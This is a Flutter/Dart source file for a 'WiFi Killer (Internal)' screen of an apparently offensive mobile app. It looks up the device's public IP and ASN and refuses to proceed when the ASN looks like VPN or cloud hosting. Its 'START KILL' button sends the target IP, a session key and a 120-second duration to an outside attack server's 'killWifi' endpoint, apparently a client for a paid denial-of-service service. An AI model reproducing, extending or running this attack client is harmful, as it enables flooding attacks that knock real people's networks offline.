import 'package:font_awesome_flutter/font_awesome_flutter.dart';
import 'dart:convert';
import 'package:flutter/material.dart';
import 'package:http/http.dart' as http;
import 'theme_provider.dart';

class WifiInternalPage extends StatefulWidget {
  final String sessionKey;
  const WifiInternalPage({super.key, required this.sessionKey});

  @override
  State<WifiInternalPage> createState() => _WifiInternalPageState();
}

class _WifiInternalPageState extends State<WifiInternalPage> {
  ThemeProvider get tp => ThemeProvider();

  String publicIp = "-";
  String region = "-";
  String asn = "-";
  bool isVpn = false;
  bool isLoading = true;
  bool isAttacking = false;

  // --- Warna Tema Hitam Ungu ---
  final Color primaryWhite = Colors.white; // Deep elegant purple (tidak neon) // Dark purple-black untuk kartu
  @override
  void initState() {
    super.initState();
    _loadPublicInfo();
  }

  Future<void> _loadPublicInfo() async {
    setState(() {
      isLoading = true;
    });

    try {
      final ipRes = await http.get(
        Uri.parse("https://api.ipify.org?format=json"),
      );
      final ipJson = jsonDecode(ipRes.body);
      final ip = ipJson['ip'];

      final infoRes = await http.get(
        Uri.parse(
          "http://ip-api.com/json/$ip?fields=as,regionName,status,query",
        ),
      );
      final info = jsonDecode(infoRes.body);

      final asnRaw = (info['as'] as String).toLowerCase();
      final isBlockedAsn =
          asnRaw.contains("vpn") ||
          asnRaw.contains("cloud") ||
          asnRaw.contains("digitalocean") ||
          asnRaw.contains("aws") ||
          asnRaw.contains("google");

      setState(() {
        publicIp = ip;
        region = info['regionName'] ?? "-";
        asn = info['as'] ?? "-";
        isVpn = isBlockedAsn;
        isLoading = false;
      });
    } catch (e) {
      setState(() {
        publicIp = region = asn = "Error";
        isLoading = false;
      });
    }
  }

  Future<void> _attackTarget() async {
    setState(() => isAttacking = true);
    final url = Uri.parse(
      "http://console.miunnst.site:5289/killWifi?key=${widget.sessionKey}&target=$publicIp&duration=120",
    );
    try {
      final res = await http.get(url);
      if (res.statusCode == 200) {
        _showAlert("✅ Attack Sent", "WiFi attack sent to $publicIp");
      } else {
        _showAlert("❌ Failed", "Server rejected request.");
      }
    } catch (e) {
      _showAlert("Error", "Network error: $e");
    } finally {
      setState(() => isAttacking = false);
    }
  }

  void _showAlert(String title, String message) {
    showDialog(
      context: context,
      builder: (_) => AlertDialog(
        backgroundColor: tp.card,
        shape: RoundedRectangleBorder(
          borderRadius: BorderRadius.circular(16),
          side: BorderSide(
            color: tp.accent.withOpacity(0.3),
          ), // Ubah ke ungu
        ),
        title: Text(
          title,
          style: TextStyle(color: tp.accent, fontFamily: 'Orbitron'),
        ), // Ubah ke ungu
        content: Text(message, style: TextStyle(color: primaryWhite)),
        actions: [
          TextButton(
            onPressed: () => Navigator.pop(context),
            child: Text(
              "OK",
              style: TextStyle(color: tp.accent),
            ), // Ubah ke ungu
          ),
        ],
      ),
    );
  }

  Widget _infoCard(String title, String value, dynamic icon) {
    return Card(
      color: tp.card,
      shadowColor: tp.accent.withOpacity(0.5), // Ubah ke ungu
      elevation: 6,
      shape: RoundedRectangleBorder(
        borderRadius: BorderRadius.circular(16),
        side: BorderSide(color: tp.accent.withOpacity(0.2)), // Ubah ke ungu
      ),
      child: ListTile(
        leading: _DynamicIcon(icon, color: tp.accent), // Ubah ke ungu
        title: Text(
          title,
          style: TextStyle(
            color: primaryWhite,
            fontWeight: FontWeight.bold,
            fontFamily: "Orbitron",
          ),
        ),
        subtitle: Text(
          value,
          style: TextStyle(color: primaryWhite, fontSize: 16),
        ),
      ),
    );
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: tp.bg,
      appBar: AppBar(
        title: Text(
          "📡 WiFi Killer ( Internal )",
          style: TextStyle(fontFamily: 'Orbitron', color: primaryWhite),
        ),
        backgroundColor: tp.bg,
        elevation: 6,
        iconTheme: IconThemeData(color: primaryWhite),
      ),
      body: Container(
        decoration: const BoxDecoration(
          gradient: LinearGradient(
            colors: [Colors.black, Colors.black],
            begin: Alignment.topCenter,
            end: Alignment.bottomCenter,
          ),
        ),
        child: Padding(
          padding: const EdgeInsets.all(16),
          child: isLoading
              ? const Center(
                  child: CircularProgressIndicator(color: Color(0xFFAA00FF)),
                ) // Ubah warna loader ke ungu
              : Column(
                  crossAxisAlignment: CrossAxisAlignment.stretch,
                  children: [
                    Text(
                      "🎯 System Information",
                      style: TextStyle(
                        fontSize: 20,
                        color: primaryWhite,
                        fontWeight: FontWeight.bold,
                        fontFamily: 'Orbitron',
                      ),
                    ),
                    const SizedBox(height: 12),

                    // Info Cards
                    _infoCard("IP Address", publicIp, Icons.language),
                    _infoCard("Region", region, Icons.map),
                    _infoCard("ASN", asn, Icons.storage),

                    const SizedBox(height: 20),

                    if (isVpn)
                      Container(
                        padding: const EdgeInsets.all(16),
                        decoration: BoxDecoration(
                          color: Colors
                              .purple[900], // Ubah background peringatan ke ungu gelap
                          borderRadius: BorderRadius.circular(12),
                          border: Border.all(
                            color: tp.accent,
                          ), // Ubah border ke ungu
                        ),
                        child: Text(
                          "⚠️ Target berasal dari VPN/Hosting.\nSerangan dibatalkan.",
                          textAlign: TextAlign.center,
                          style: TextStyle(
                            color: primaryWhite,
                            fontFamily: 'ShareTechMono',
                          ),
                        ),
                      ),

                    if (!isVpn)
                      Center(
                        child: ElevatedButton.icon(
                          onPressed: isAttacking ? null : _attackTarget,
                          icon: Icon(Icons.wifi_off, color: primaryWhite),
                          label: Text(
                            isAttacking ? "ATTACKING..." : "START KILL",
                            style: const TextStyle(
                              fontFamily: 'Orbitron',
                              fontWeight: FontWeight.bold,
                            ),
                          ),
                          style: ElevatedButton.styleFrom(
                            backgroundColor:
                                tp.accent, // Ubah tombol ke ungu
                            foregroundColor: primaryWhite,
                            padding: const EdgeInsets.symmetric(
                              horizontal: 40,
                              vertical: 16,
                            ),
                            shape: RoundedRectangleBorder(
                              borderRadius: BorderRadius.circular(30),
                            ),
                            elevation: 10,
                            shadowColor: tp.accent.withOpacity(
                              0.5,
                            ), // Ubah shadow ke ungu
                          ),
                        ),
                      ),
                  ],
                ),
        ),
      ),
    );
  }
}

// WEBA2APK_DYNAMIC_ICON_START
class _DynamicIcon extends StatelessWidget {
  final dynamic icon;
  final double? size;
  final Color? color;

  const _DynamicIcon(this.icon, {Key? key, this.size, this.color}) : super(key: key);

  @override
  Widget build(BuildContext context) {
    if (icon == null) return const SizedBox(width: 0, height: 0);
    bool isFontAwesome = false;
    try {
      if (icon.runtimeType.toString().contains('FaIcon') || 
          icon.toString().contains('FaIcon') ||
          icon.toString().contains('font_awesome_flutter') ||
          icon.fontPackage == 'font_awesome_flutter') {
        isFontAwesome = true;
      }
    } catch (_) {}
    return Center(
      widthFactor: 1.0,
      heightFactor: 1.0,
      child: isFontAwesome ? FaIcon(icon, size: size, color: color) : Icon(icon, size: size, color: color),
    );
  }
}
// WEBA2APK_DYNAMIC_ICON_END
